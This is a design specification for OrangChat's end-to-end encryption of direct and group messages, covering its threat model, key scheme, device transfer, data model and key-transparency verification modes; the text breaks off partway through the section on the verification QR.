# End-to-end encryption for DMs and group DMs

OrangChat encrypts DM and group DM content on the sending device. This document specifies the implemented protocol, its threat model and verification modes, device enrollment and transfer, the data model, and the limits that remain. This doc was made with ai.

## Contents
- [Overview](#overview)
- [1. Threat model](#1-threat-model)
- [Adding a PC and phone](#adding-a-pc-and-phone)
- [2. Shape of the scheme](#2-shape-of-the-scheme)
- [3. Where private keys live](#3-where-private-keys-live)
- [4. Device transfer: nearby + a second factor](#4-device-transfer-nearby--a-second-factor)
- [5. Data model](#5-data-model)
- [6. Trust, verification, and device authorization](#6-trust-verification-and-device-authorization)
- [7. Attachments](#7-attachments)
- [8. Notifications](#8-notifications)
- [9. What has to move client-side](#9-what-has-to-move-client-side)
- [10. Open decisions](#10-open-decisions)
- [11. Implementation order](#11-implementation-order)

## Overview

The goal is that, for `dm` and `group_dm` channels, the server stores and forwards message content it cannot read, **including a server that actively tries**. This is a technical inability, not a policy of not reading: it holds against an operator who controls the database, the application code served to clients, and every byte on the wire. Keys are generated on the device, never sent to the server, and never leave the device on which they were created. A second device is enrolled through a face-to-face pairing (physical proximity) plus a TOTP check, not by copying a key out of a file.

Every DM is end-to-end encrypted. There is no unencrypted mode and no opt-out. What varies is **how the recipient's key is authenticated**, which has two settings (§6):

| | **Encrypted** (default) | **Encrypted + Verified** (strict) |
| --- | --- | --- |
| Key authentication | key transparency log, inclusion proofs, self-monitoring | human QR scan / safety-number comparison |
| Guarantee | server substitution is **detected**, publicly logged, attributable | server substitution is **prevented**; no CK is wrapped to an unconfirmed key |
| User action | none | one in-person scan, or a call to compare digits |
| Blocks sending | never | until verification completes |

Both modes use the same ciphertext, the same keys, and the same server-blind storage. The default is not "encryption off" and must never be described that way in code, copy, or UI: the difference is prevention versus detection of a first-contact key substitution, not encryption versus plaintext.

An earlier draft made verification mandatory everywhere. That is the strongest answer to first contact, but it makes the product unusable with contacts who are not physically present, so verification is now opt-in strict mode rather than the baseline. §6.1 explains why key transparency makes the default defensible, and §6.4 is precise about what the default does not provide.

Server channels (`type = "text"`) stay in plaintext. They have public history, role-based access, moderation, audit logs, and search that all depend on the server reading content, and a server admin can already read every message by definition. Encrypting them would provide little benefit and would require the changes described below.

### Settled implementation decisions

- **The epoch id is minted by the client, not the server.** Every wrapping is bound to it as the HKDF salt before the request is sent, so a server-assigned id would have to be predicted before it existed. It is 128 bits of CSPRNG.
- **Inclusion and consistency proofs are the log itself.** For a hash chain, proving entry *N* is under head *H* means replaying entries *N…H*; a device log is a handful of entries. `GET /e2ee/users/:id/devices?since=N` returns exactly that range and the client replays it against its pinned head. There is no Merkle tree because none is needed at this size; a public mirror and external auditors (§6.1) can be added without changing the entry format.
- **Clients pin every entry hash, not merely the head.** Gossip is only checkable
  in that way: a server that equivocated at seq 2 and then advanced past it would
  be invisible to a device whose own head had already passed it. The list is short
  by construction and lives beside the pinned commitment.
- **What gets encrypted is a payload, not a string.** The server assigns the message cuid after the client seals it, so the cuid cannot be bound in the AAD (§2). The payload therefore carries `sentAt`, `replyTo`, a client-side id, the attachment keys, and the gossiped heads, and clients render those values. Messages sealed before this format existed are bare UTF-8 and are still read as text rather than rejected.
- **Signatures are 64 raw bytes, never DER.** WebCrypto emits `r‖s` and the Rust server parses the same; the JCA emits DER, so the Kotlin mirror converts in both directions. An error here fails silently and only across platforms, which is the drift the pinned vectors are intended to catch.

---

## 1. Threat model

**Protected against**

- A database dump, a stolen backup, or a compromised Postgres/Redis host.
- The application server reading DM content, either live or later.
- An operator (including the project operators) served a subpoena for DM content.
- A malicious or compromised Cloudinary: attachment bytes are already sealed today, but with a key the server holds; after this change they are sealed with a key the server does not hold.
- A malicious server inventing a device for an existing, pinned E2EE identity; client-validated authorization signatures prevent that device from receiving a CK.
- A malicious server substituting a *first* identity at first contact: **prevented outright in strict mode** (§6), where no CK is wrapped to a key a human has not confirmed out of band.
- The same attack in default mode is **detected rather than prevented**: the substituted identity must be published in an append-only log, where the victim's own devices see an identity they never created and independent auditors see the equivocation (§6.1). The window is bounded, the evidence is permanent, and the substitution is not deniable. See §6.4 for the precise guarantee.
- A malicious server equivocating, for example by showing different device logs to different people, through inclusion/consistency proofs, self-monitoring, and gossip (§6.1).
- A malicious *member* of a group DM forging a message from another member. Per-sender signatures (§2) make authorship asymmetric, so holding the shared conversation key does not confer the ability to speak as someone else.

**Not protected against**

- A compromised endpoint. If the user's phone or browser is compromised, the plaintext is present on the device. This is inherent to E2EE rather than a shortcut in the design.
- Metadata. The server continues to know who talks to whom, when, how often, message sizes, attachment sizes, membership changes, read receipts, and online status. Hiding metadata requires a different and substantially harder design.
- The other participant. They can screenshot, copy, or report anything the user sends.

**Client-side code injection.** OrangChat runs community-contributed JavaScript (`packages/marketplace/src/plugins`) and CSS (themes, profile themes, `User.customCss`, `User.profileCss`) inside the page that holds decrypted messages. Plugins are bundled at build time from reviewed pull requests, so this is a supply-chain risk of the same kind as any npm dependency, not a runtime upload vulnerability. E2EE raises the impact of a bad merge: previously it leaked data the server already had; with E2EE it breaks the confidentiality guarantee. §3 selects key storage to limit the worst case, and §10.6 covers the remaining issues.

---

## Adding a PC and phone

Private identity keys are never copied. Each device creates its own non-extractable identity key; the transfer copies only the encrypted-conversation history keys and authorizes the new device.

To add an Android phone from a PC that is already authorized:

1. Sign in to the same OrangChat account on both devices. Enable TOTP two-factor authentication if an authenticator app is available; accounts without one use a one-time email code instead (§4.4).
2. On the PC, open **Settings → Encryption → Add another device**. The PC displays a one-time device-transfer QR code.
3. On the phone, open **Settings → Encryption → Add this phone → Scan code from PC** and point OrangChat's built-in camera scanner at the QR code. The system Camera app plus **Open OrangChat** remains an alternative.
4. Read the confirmation screen before continuing. It explains that the phone creates its own Android Keystore identity, both devices compare a safety code, the authorized PC must provide a fresh security code, and only then are encrypted history keys transferred. Nothing is transferred until **Continue transfer** is tapped.
5. Compare the six digits on both screens. Cancel if they differ; otherwise tap **The digits match** on both devices.
6. Enter a fresh security code on the already-authorized PC: a current TOTP code when the account has an authenticator, otherwise the six-digit code emailed to the account address. It encrypts the history bundle to the phone and signs the phone into the append-only device log.
7. Wait for the phone to report that it is authorized. It then appears in the device list and can decrypt existing history.

The reverse direction also works: a new PC can display its device code and an already-authorized phone can scan it. Pasting a complete `orangchat://device-transfer?...` value remains a fallback, not the primary desktop workflow.

Android 12 (API 31) or newer is required. API 31 is the first Android release whose Keystore supports a non-extractable ECDH agreement key; supporting older versions would contradict the private-key guarantee in §3.

---

## 2. Shape of the scheme

The v1 scheme is not the Double Ratchet. The model matches what a group DM is:
**one symmetric conversation key per epoch, wrapped separately to every member
device.**

```text
Device Identity Key (per device, never leaves it)
  ├── IK-sig   ECDSA P-256   - signs this device's key bundle
  └── IK-dh    ECDH  P-256   - receives wrapped conversation keys

Conversation Key  CK          AES-256-GCM, random, per (channel, epoch)
  └── wrapped once per member device:
        shared  = ECDH(ephemeral_priv, device.IK-dh_pub)
        wrapKey = HKDF-SHA256(shared, salt=epochId, info="orangchat/ck-wrap/v1")
        wrapNonce = 12 random bytes, stored beside the envelope
        envelope  = AES-256-GCM(wrapKey, wrapNonce, CK, aad=epochId ‖ deviceId)

Message Key  MK = HKDF-SHA256(CK, info = "orangchat/msg/v1" ‖ senderDeviceId ‖ seq)
  nonce      = 96 zero bits            - see "Nonces" below, do not randomise
  ciphertext = AES-256-GCM(MK, nonce, plaintext, aad)
  aad        = channelId ‖ epoch ‖ senderDeviceId ‖ senderUserId ‖ seq

Sender signature (mandatory, every message)
  sig = ECDSA-P256-SHA256(sender IK-sig_priv,
          "orangchat/msg-sig/v1" ‖ channelId ‖ epoch ‖ senderDeviceId
          ‖ senderUserId ‖ seq ‖ SHA-256(ciphertext ‖ nonce ‖ aad))
```

**Why per-message keys instead of using CK directly.** Several devices send under
one CK. Random nonces under a shared key start colliding around 2³² messages, and
GCM nonce reuse is catastrophic rather than a gradual degradation. Deriving MK
from `senderDeviceId || seq` gives every sender a private key space, so no two
devices can collide regardless of how the counter is managed.

**Why AAD binds sender and epoch.** Without it the server could replay Alice's
ciphertext attributed to Bob, or into another epoch. The AAD cannot bind
`messageId`, because the server assigns the cuid after the client encrypts; the
plaintext envelope therefore carries its own `sentAt`, `replyTo`, and client-side
id, and the client displays those values rather than the server's copy. The
server can still misreport ordering and timestamps, but it cannot alter content
or authorship.

**Why a per-sender signature, and why AAD is not enough.** CK is symmetric and
shared by every device in the conversation. `senderDeviceId` and `seq` are public,
since they are in the AAD rather than secret, so *any member holding CK can derive
another member's MK* and produce ciphertext that decrypts and authenticates as
somebody else. A shared secret provides confidentiality; once more than one party
holds it, it cannot provide authorship. Against the server the AAD binding is
sufficient because the server never has CK; against a malicious group member it
provides no protection. This is why Signal's sender-keys and MLS add a per-sender
signing key on top of the group secret.

Therefore: **every message is signed by the sending device's `IK-sig`, and a
receiving client MUST verify that signature against the sender device's
authorized bundle (§6) before rendering.** An unsigned or badly-signed message
is a hard failure, not a downgrade. Consequences:

- Message franking (§10.4) works, and only works, because of this. Verifying a
  GCM tag proves *someone in the conversation* wrote the message; verifying the
  signature proves *which device* did. A report backed only by a GCM tag is
  forgeable by anyone in the group, including the reporter.
- Deniability is lost. Signed messages are transferable proof of authorship to
  third parties, which the shared-CK scheme alone did not provide. A product
  that ships reporting and franking cannot simultaneously promise "reports prove
  authorship" and "authorship is deniable", so the product copy must state which
  property it offers. If deniable 1:1 DMs are added later, they belong in the v2
  Double Ratchet mode alongside forward secrecy, not here.

**Nonces.** The following rules are specified rather than left to implementers:

- *Message nonce is all zeroes, deliberately.* MK is already unique per
  `(CK, senderDeviceId, seq)`, so each MK encrypts exactly one message and a
  fixed nonce is safe; this is the standard key-per-message construction.
  Randomising it is unsafe: 96-bit random nonces start colliding
  around 2³² messages, and a per-device counter that is not truly monotonic
  across reinstall, restore or a duplicated cache silently repeats. The safety
  argument rests entirely on **`seq` never repeating for a given
  `(CK, senderDeviceId)`**, so `seq` is persisted with the epoch, is monotonic,
  and a client that cannot prove monotonicity (restored cache, unclear state)
  MUST mint a new epoch rather than guess.
- *Wrap nonce is 12 random bytes*, stored in `KeyEnvelope.wrapNonce`. Each wrap
  uses a fresh ephemeral ECDH key, so the wrapKey is one-shot and random is fine.
- Test vectors in `packages/shared` pin both, so web and Kotlin cannot drift into
  incompatible-or-worse-unsafe nonce handling.

### Epochs and rotation

A new epoch (new CK, re-wrapped to everyone) is minted on:

- conversation creation,
- any participant added or removed,
- any participant adding or removing a device,
- 30 days or 10 000 messages, whichever comes first,
- manual "reset encryption" in channel settings.

A removed member keeps the epochs they already had. Those messages were available
to them while they were members, so this is not a new disclosure. They cannot read
anything from the new epoch.

### Guarantees and limitations

- **Forward secrecy: partial.** Compromising a device today exposes the epochs
  whose CKs it still holds, which for readable history is all of them. This is
  the same trade-off WhatsApp and Signal make for backups and multi-device
  history: "new phone can read old messages" and strong forward secrecy cannot
  both hold. Readable history was chosen. The UI must state this explicitly and
  must not claim parity with Signal.
- **Post-compromise security:** an epoch rotation after the attacker's device is
  removed locks them out of everything after.
- Roadmap: a Double Ratchet (or MLS) for 1:1 DMs in v2 for people who want the
  stronger property, as a per-conversation "disappearing/forward-secret mode"
  that explicitly does not sync history to new devices.

---

## 3. Where private keys live

Private keys are **non-extractable**. This differs from storing encrypted key
material: the raw bytes never exist in application memory on either platform.

| | Web | Android |
|---|---|---|
| Generation | `crypto.subtle.generateKey({name:"ECDH",namedCurve:"P-256"}, false, …)` | `KeyPairGenerator` with `AndroidKeyStore`, `setIsStrongBoxBacked(true)` when available |
| Storage | the `CryptoKey` handle in IndexedDB (structured-clone; the browser keeps the material outside JS) | Keystore / TEE / StrongBox |
| Unlock | none by default; optional "require unlock" via WebAuthn PRF | `setUserAuthenticationRequired(true)` for the transfer key |
| Export | impossible | impossible |

P-256 was chosen rather than X25519/Ed25519 because **it can be non-extractable
in both WebCrypto and the Android Keystore.** libsodium.js is a better curve on
paper but a worse choice in this system: it would expose the identity key to
JavaScript as bytes in a page that renders user-authored markdown, CSS, and
profile HTML. Any script-execution bug in that surface would then yield the
identity key itself. Code that can *use* a key while the tab is open is a serious
issue; code that can *exfiltrate* it controls the account's future traffic on
every device that trusts it. This property takes precedence over curve choice.

CKs are unavoidably present in JS memory for bulk decryption. At rest they are
wrapped under an AES-GCM key that is itself non-extractable, so a stolen
IndexedDB dump is inert without the origin's key handles.

Desktop (`platforms/desktop-electron`) is Electron loading the live site, so it
inherits the web path with its own origin storage. It is a distinct device with
its own identity key, which is the intended behavior.

---

## 4. Device transfer: nearby + a second factor

The requirement is that moving keys to another device uses a private connection
between the two devices, requires them to be nearby, and requires a fresh security
code for the copy.

**The identity key is not what moves.** It cannot move because it is
non-extractable by design. The new device generates its *own* identity key. What
crosses the room is the **history bundle**: the CKs for past epochs, which makes
old messages readable. Future messages work because the new device is published
into the user's device list and all participants rotate to an epoch wrapped for
it as well.

This is stronger than copying a key: two devices are never cryptographically the
same principal, so one can be revoked without affecting the other.

### Flow

```text
NEW phone                     OLD PC (signed in, holds history)         SERVER
  │                                    │                                  │
  │                                    │ 1. create transferId + pairSecret │
  │◀──────── camera scans PC QR ───────│   transferId ‖ pairSecret(32B)    │
  │                                    │                                  │
  2. generate IK-sig / IK-dh (non-extractable)                            │
  │── public IKs + self signature (no pairSecret) ────────────────────────▶│
  │                                    │◀────── opaque public hello ───────│
  │                                    │                                  │
  3.        both derive: SAS = HKDF(ECDH ‖ pairSecret)[0..6]              │
  │         show 6 digits on both screens; human confirms they match      │
  │                                    │                                  │
  4.                                   │ prompt for TOTP / email code ───▶│
  │                                    │◀── transferGrant (60s, 1 use) ───│
  │                                    │                                  │
  5. history bundle = AES-GCM(HKDF(ECDH ‖ pairSecret), {epoch CKs})       │
  │◀═══ WebRTC datachannel, LAN-only ══│    (or opaque relay, §4.3)       │
  │                                    │                                  │
  6. OLD signs ("add-device/v1" ‖ userId ‖ new IK pubs ‖ transferId)
  │  POST /devices {IK pubs, self sig, authorization sig, transferGrant} ──▶│
  │                                    │            publishes device, bumps epochs
```

### 4.1 Proximity

The QR scan **is** the proximity proof: a camera needs line of sight, and the
`pairSecret` inside it never touches the network. Everything downstream is
encrypted to a key that only exists if someone physically pointed a camera at a
screen.

The transport is additionally restricted to the local network: WebRTC with no TURN
servers configured for this data channel, and the selected candidate pair must be
`host`/`prflx` (or mDNS `.local`); `relay` and `srflx` pairs that traversed a
different network are refused. The devices must be on the same Wi-Fi network,
connected by USB tether, or not connected at all.

This restriction is a strong heuristic rather than a proof: two devices on the
same corporate VPN can appear local. The QR scan and SAS comparison provide the
authentication guarantee; the LAN restriction is defense in depth and a signal
to the user to bring the devices together.

### 4.2 SAS

Six digits derived from the ECDH output and `pairSecret`, shown on both screens
and confirmed by a human tap. This defeats a relay attacker who obtained the QR
contents (by photographing it over a shoulder or through screen sharing) but is
not the device in the room. The SAS step is required: the QR alone provides
confidentiality, not authentication.

### 4.3 Fallback transport

If the datachannel cannot be established (captive portal or AP client isolation),
transfer falls back to `POST /transfers/{id}/blob`: the server stores an opaque
ciphertext for 90 seconds, allows a single fetch, then deletes it. The server
holds the blob but none of the key material, since `pairSecret` came from the QR.
The security properties are the same and latency is worse. A completed SAS
confirmation is still required to unlock the upload.

This path is used specifically on hostile networks, so hardening the endpoint is
part of the design rather than an implementation detail:

- `transferId` is **128 bits of CSPRNG output**, not a cuid. Cuids embed a counter
  and a timestamp and are close to guessable; this value is the only obstacle
  between an on-path attacker and a fetch race.
- Fetching is **single-use and rate-limited**: a handful of attempts per
  `transferId` and per source, after which the transfer is burned and must be
  restarted. A burned transfer is reported in the UI as a failure rather than
  retried silently.
- Winning the race provides the attacker with nothing: the blob is sealed under
  `HKDF(ECDH ‖ pairSecret)`, and `pairSecret` only ever existed on the QR. These
  controls are defense in depth against traffic analysis and denial rather than
  the security boundary. If a fetched-and-deleted blob never reaches the real
  device, that failure must be reported explicitly.

### 4.4 2FA

The **old** device submits a fresh second-factor code to `POST /devices/transfer-grant`.
The server returns a 60-second single-use grant bound to
`(userId, transferId, newDeviceIkFingerprint)`. The grant enforces the code and
server policy, but it is **not** cryptographic authority to add a device.
`POST /devices` also carries an authorization signature made by the old device’s
`IK-sig`. Clients validate that signature and its chain before wrapping any CK.
An operator cannot bypass this by changing the server-side validation: peers do
the same validation locally and reject the invented device.

Two kinds of code buy the grant, decided by what the account has enrolled:

- **TOTP** (`services/totp.rs`) when the account has an authenticator app. The
  code is verified, or a single-use backup code is consumed.
- **A one-time email code** when it does not. `POST /e2ee/transfer-grant/email-code`
  mints a six-digit code into the same `EmailLoginCode` table as sign-in
  (10-minute lifetime, five attempts, one live code per account) and emails it;
  `POST /e2ee/transfer-grant` then takes the code plus the returned `loginToken`.

The email path exists because demanding TOTP from an account with no authenticator
app, which cannot enroll one without already having one, would lock the account
out of transfer. Its proof is mailbox possession, the same proof used by the
second factor in sign-in.

Policy consequences:

- **A second factor is always required.** TOTP where one is enrolled, an emailed
  code otherwise. Without a code of either kind there is no second device, and
  the single-device path displays a "you will lose your history if you lose this
  device" warning.
- Account lockdown (`User.lockdownAt`) blocks transfer grants outright. Lockdown
  means nothing new attaches to the account, and a device is a new attachment.
- A transfer grant is a security event: audit log entry, push to every other
  device, and email.

---

## 5. Data model

```prisma
model Device {
  id            String   @id @default(cuid())
  userId        String
  name          String            // "Pixel 8", "Firefox on Linux"
  platform      String            // "web" | "android" | "desktop"
  ikSigPub      Bytes             // SPKI, ECDSA P-256
  ikDhPub       Bytes             // SPKI, ECDH  P-256
  bundleSig     Bytes             // self-signature over the two keys + userId
  authorizedBy  String?           // null only for the first (genesis) device
  authorizationSig Bytes?         // IK-sig signature by authorizedBy
  createdAt     DateTime @default(now())
  lastSeenAt    DateTime @default(now())
  revokedAt     DateTime?
  user          User     @relation(fields: [userId], references: [id], onDelete: Cascade)
  keyEnvelopes  KeyEnvelope[]
  @@index([userId])
}

model ChannelEpoch {
  id         String   @id @default(cuid())
  channelId  String
  epoch      Int
  createdAt  DateTime @default(now())
  createdBy  String            // device id that minted the CK
  channel    Channel  @relation(fields: [channelId], references: [id], onDelete: Cascade)
  envelopes  KeyEnvelope[]
  @@unique([channelId, epoch])
}

model KeyEnvelope {
  id           String @id @default(cuid())
  epochId      String
  deviceId     String
  ephemeralPub Bytes            // sender's one-off ECDH pub for this wrap
  wrapNonce    Bytes            // 12 random bytes, per envelope
  wrapped      Bytes            // AES-GCM(CK) - server-opaque
  epoch        ChannelEpoch @relation(fields: [epochId], references: [id], onDelete: Cascade)
  device       Device       @relation(fields: [deviceId], references: [id], onDelete: Cascade)
  @@unique([epochId, deviceId])
  @@index([deviceId])
}

model DeviceLogEntry {
  id           String   @id @default(cuid())
  userId       String
  seq          Int               // per-user, gapless, append-only
  kind         String            // "genesis" | "add-device" | "revoke"
  payload      Bytes             // the signed statement itself
  entryHash    Bytes             // SHA-256(prevHash ‖ payload)
  prevHash     Bytes?            // null only at seq 0
  signature    Bytes             // by genesis (seq 0) or an authorized device
  createdAt    DateTime @default(now())
  @@unique([userId, seq])
  @@index([userId])
}
```

`DeviceLogEntry` is the transparency log of §6.1. It is append-only at the
application layer *and* hash-chained, so the server cannot rewrite history
without every client that cached a later `entryHash` noticing. Rows are never
updated or deleted, including on revocation.

Changes to existing tables:

```prisma
model Channel {
  // …
  e2ee        Boolean @default(false)   // one-way latch: never goes back to false
  epochNumber Int     @default(0)
}

model Message {
  // …
  ciphertext Bytes?        // envelope; null on plaintext messages
  encEpoch   Int?
  encVersion Int?          // 1
}
```

`content` stays `String NOT NULL` and is written as `""` for encrypted messages.
This is deliberate: every existing query, DTO builder, and `content ILIKE` search
continues to compile and finds nothing, rather than matching a base64 blob or
throwing on a null. A search for `\.content` identifies code that assumed
plaintext.

`Channel.e2ee` is a latch. Once true it never returns to false, or an attacker
who controls the server can downgrade a conversation to plaintext and the clients
would happily comply. Clients must refuse to *send* plaintext into a channel they
have ever seen as encrypted, independently of what the server currently claims.

---

## 6. Trust, verification, and device authorization

The server does not decide which devices belong to a user. Device membership is
an append-only, client-verifiable signature graph:

1. The first device is the **genesis device**. It self-signs a genesis statement
   containing `userId`, both identity public keys, and a random identity
   generation id. That statement’s hash is the user’s E2EE identity commitment.
2. A later device is valid only when its complete bundle is signed by the
   `IK-sig` of an active device already reachable from that genesis statement.
   The signed bytes include the new keys, `userId`, `transferId`, and protocol
   domain separator; signatures cannot be moved between accounts or requests.
3. Every client validates the complete chain itself. It must not wrap a CK, accept
   an epoch, or send an encrypted message while the chain is missing, invalid,
   forked, or contains an unauthorized device.
4. Revocations are signed operations too. Rows are never deleted. A lost last
   device cannot be bypassed through account recovery: the user must create a new
   E2EE identity and loses the old history, and every peer sees an identity change
   that requires verification again.

This prevents a malicious server from generating a key pair, inserting it into
the device list, and receiving a wrapped CK. The fake device has no authorization
signature from an existing device. TOTP, sessions, database access, or server
administrator privileges cannot manufacture that signature. A compromised
authorized endpoint still can; endpoint compromise is outside the threat model.

There is one unavoidable bootstrap boundary: before a peer has pinned the genesis
commitment, a malicious server can substitute a different first identity. No
protocol can authenticate a never-before-seen key using only data supplied by
that same untrusted server.

**There is no TOFU mode**, in the sense of "accept whatever key arrives and never
check it again". Both modes authenticate the key; they differ in whether the
check is a human comparison up front or a continuous automated audit.

**Default mode - Encrypted.** The client accepts the peer's genesis commitment
from the server *only* against a verified inclusion proof in the transparency log
(§6.1), pins it, and monitors it from then on. A substituting server must publish
its forgery into an append-only log where the victim's own devices and third-party
auditors are looking. Sending is never blocked.

**Strict mode - Encrypted + Verified.** The client does not create, wrap, or
accept a CK for a peer whose genesis commitment has not been confirmed out of
band. No ciphertext exists before verification, so a substituted key has nothing
to decrypt. Messages typed beforehand are **queued locally, encrypted at rest, and
never handed to the server**, rather than being sent insecurely with a warning.
The compose box stays usable; delivery waits.

In both modes, once a commitment is pinned, any genesis change, rollback, fork,
invalid device authorization, or unexplained disappearance is a hard failure
rather than a dismissible notice.

Safety numbers are derived from both pinned genesis commitments, not from a
server-returned device list. Adding a correctly authorized child device does not
change the safety number; replacing the E2EE identity does.

### 6.1 Key transparency, in v1

Key transparency is what makes the default mode defensible, so it is in v1 scope
rather than a later addition. This builds on established work: CONIKS in academic
research, Google Key Transparency, WhatsApp's Auditable Key Directory, and Apple's
iMessage Contact Key Verification. The implementation should follow these designs
rather than invent new constructions.

- Every identity event is an entry in the hash-chained, append-only
  `DeviceLogEntry` (§5). Each entry commits to the previous one.
- A client fetching a peer's device list also fetches an **inclusion proof**, and
  a **consistency proof** against the log head it last saw. It refuses to proceed
  on a head that moved backwards, forked, or omits an entry it has already seen.
- **Self-monitoring is the mechanism that closes first contact without a human.**
  Every account continuously audits its *own* log. If the server mints a fake
  genesis for Vakaris and serves it to a stranger, Vakaris's real devices see an
  identity in their own log that they never created and raise a hard failure. The
  victim's devices detect the attack without requiring action from the sender,
  which is why the default mode does not depend on the sender.
- Clients **gossip log heads** in-band: every device of an account cross-checks
  heads it has seen for shared contacts, and heads are carried inside
  already-encrypted messages. A server that equivocates must keep every false
  account consistent across every device of every participant indefinitely; one
  mismatch is a hard failure.
- **Third-party auditors and a publicly mirrored log are the goal state.** Gossip
  alone is weaker than an independent auditor. Include gossip in v1, design the log
  so external auditors can be added without a format change, and treat auditor
  onboarding as the change that upgrades the default mode's guarantee from "our
  clients would notice" to "anyone can check".

### 6.2 Verifying at a distance

Strict mode's scan assumes two people in one room. Most conversations are not, so
this case determines whether strict mode is usable in practice.

**Manual verification is not expected of most users; this is the design intent.**
Default mode already authenticates the key against the transparency log and
monitors it continuously. Remote users are not unprotected until they verify;
they are covered by detection rather than prevention. The UI must not prompt them
toward a step they cannot perform. An unverified contact in default mode is the
normal, expected state, not a warning.

For users who want prevention remotely, the safety number must travel over a
channel the OrangChat server does not control. The options are ranked below by
the assurance they provide:

1. **A phone call or video call on another network.** The key is authenticated by
   recognising a voice or face. This is inexpensive and strong against an operator
   who controls OrangChat but not the telephone network. Live conversational
   impersonation of someone known to the user is a much higher bar than swapping
   a key in a database.
2. **A different messenger the user already trusts** (Signal, iMessage). This is
   sound, with the trust relocated explicitly: it asserts that whoever compromised
   OrangChat did not also compromise that channel. That is usually true, and the
   assumption must be stated rather than presented as independent assurance.
3. **Meeting later.** Start in default mode and scan when the users next meet.
   Verification is not time-limited, and the comparison at that point
   *retroactively reveals* a past substitution even though it cannot undo it
   (§6.4).
4. **An OrangChat voice call, the weakest option, must not be presented as
   verification.** LiveKit media traverses the SFU in plaintext to the SFU
   (§10.5), so the operator in the threat model sits in the media path. Comparing
   digits over a channel the attacker controls is not out-of-band. Until call E2EE
   ships, the client must refuse to treat an in-app call as a verification channel.

The practical consequence: **strict mode is for people who can meet, call, or
already share another trusted channel.** This is a real limit, and the setting's
description must state it rather than implying that everyone can reach the
strongest guarantee through effort alone.

### 6.3 Groups

Pairwise safety numbers work for a DM and do not scale to a `group_dm`: N members
means N(N−1)/2 comparisons, which users do not perform.

- **Default mode is the only supported group mode in v1.** Transparency-log
  authentication and self-monitoring apply per member exactly as in a DM, with no
  human step and no O(N²) work.
- **Strict mode is DM-only in v1.** Applying the DM rule to groups would let one
  strict member block a twenty-person conversation until they had personally
  verified nineteen people, imposing a substantial cost on a group that did not
  opt in. If a strict user joins a group, their strict policy does not apply there,
  and the UI states this on the group rather than silently downgrading in the
  background.
- **Transitive display, not transitive enforcement.** Members already verified
  1:1 appear as verified inside the group. This is informational; it does not gate
  sending.
- **Group safety number**: a deterministic hash over every member's pinned genesis
  commitment, sorted. It changes when membership changes or when anyone resets
  their identity, allowing members to confirm at a glance that they are in the same
  group with the same people. Display it without requiring its use.

Strict groups are a legitimate v2 feature: they need an enforcement-grade
transitive-trust model and a defined approach to invites. Deferring them is a
deliberate scope decision, not an oversight.

### 6.4 What each mode does and does not promise

The following wording must be used in internal documentation and UI copy, because
the distinction is the core of the security argument:

- **Default mode does not prevent first-contact substitution.** It makes the
  substitution detectable, permanently logged, and attributable. A server that
  tries must publish evidence into a structure the victim's own devices audit.
  Accurate phrasing is *"the server cannot read your messages without being
  caught"*, not *"the server cannot read your messages"*.
- **Strict mode prevents it.** No CK is ever wrapped to an unconfirmed key, so
  there is no window and nothing to detect. This is the mode that supports the
  unqualified claim.
- **Neither mode is retroactive.** Enabling strict on an existing conversation does
  not protect messages already sent under earlier epochs whose CKs are already
  distributed. It can *reveal* a prior substitution because the safety number will
  not match; that is the highest-signal security event the app can produce and
  must be surfaced as a full-screen failure rather than a toast.
- Product copy must quote the default mode's guarantee. Claims specific to strict
  mode must not be applied to the product as a whole.

### 6.5 Mode semantics: scope, asymmetry, conversion

**Strict is a per-user policy, scoped in effect to a conversation.** It is set
globally ("require verification for anyone new") or per conversation, and it never
mutates anybody else's account.

- **A strict user talking to a non-strict user does not turn the other person
  strict.** The strict client refuses to wrap a CK to an unverified peer, so *that
  conversation* cannot send until verification completes. The other user's global
  setting is untouched and their other conversations are unaffected. A design that
  lets one account change another account's security policy would be a remote
  setting-mutation primitive and a griefing vector; the effect must remain scoped
  to the conversation.
- **The outcome is mutual even though the policy is not.** Verification pins both
  directions, so once it completes both parties are verified regardless of who
  required it.
- **Both ends need copy for the blocked state**; otherwise it appears to be a bug
  to the user who did not enable strict mode: *"Vakaris requires verification
  before messaging. Scan their code or compare safety numbers to continue,"* with
  the flow one tap away.

**A conversation can be converted to strict at any time.** The mechanism already
exists: verify, then mint a new epoch (§2). The new CK is wrapped only to verified
devices. No new concepts are needed, and history remains readable under its old
epochs, subject to the non-retroactivity in §6.4.

**Downgrading out of strict is deliberate, not a latch.** Unlike `Channel.e2ee`
(§5), strict is a user policy rather than a channel property, and users may
legitimately change their minds. Turning it off requires local re-authentication
and posts a visible event in the conversation, so a hijacked session cannot relax
it quietly and neither party can be downgraded without the other seeing.

### 6.6 Where the choice surfaces

Surface verification in existing workflows rather than in a settings page users
are unlikely to open. In priority order:

1. **The friend-add QR, the highest-value entry point.** Adding a contact in person
   by scanning their code verifies them within a gesture the user is already
   making. No separate security workflow or explanation is required, and every
   contact added this way is permanently verified with no additional steps.
2. **A persistent indicator in the DM header**: a small control with three states,
   verified, encrypted (unverified), and identity changed, that opens the safety
   number and "Scan QR" screen. It is always available without obstructing the
   conversation.
3. **Escalation moments are the only cases using blocking UI.** Identity reset,
   unauthorized device, and log fork produce a blocking interstitial as described
   in §6. For many users this is their first exposure to verification, so the copy
   must be self-contained.
4. **Global toggle in Privacy & Safety**, next to `dmPrivacy` and lockdown:
   "Require verification before messaging anyone new." Off by default, with a per
   conversation override in DM settings.
5. **Onboarding shows an explainer rather than a choice.** At genesis, one line
   states that messages are end-to-end encrypted and contacts can be verified in
   person for additional protection. Prompting for a mode at signup would produce
   uninformed choices.

Do not mark unverified default-mode conversations with warning styling. Default
mode is secure; presenting it as deficient would train users to ignore the
escalation indicator in case 3, which is the one that matters.

**Every surface must be usable by someone with no knowledge of cryptography.**
This is a requirement rather than a polish item: users cannot act on a guarantee
they cannot describe, and the escalation states in case 3 are useless to someone
without a model of what changed. Therefore:

- Provide one plain-language explainer, written in terms of locks, keys, and a
  logbook, reachable from every surface that mentions encryption: the conversation
  indicator, the conversation intro, the Encryption settings page, and the Privacy
  toggle. `HowEncryptionWorks.tsx` on web and `EncryptionExplainer.kt` on Android
  must remain aligned so both clients present the same model.
- Show the two modes as a **choice between two encrypted options**, never as a
  single switch. A lone toggle labelled "verify before sending" reads as
  "encryption: off/on", which is the misreading §6 forbids. Both cards state that
  messages are encrypted; the stated difference is prevention versus detection.
- Keep jargon out of the primary path. Introduce "safety number" as the value read
  aloud on a call, after the sentence explaining its purpose, not before it.

### 6.7 The verification QR

The contact-verification QR carries the **genesis identity commitment**, from
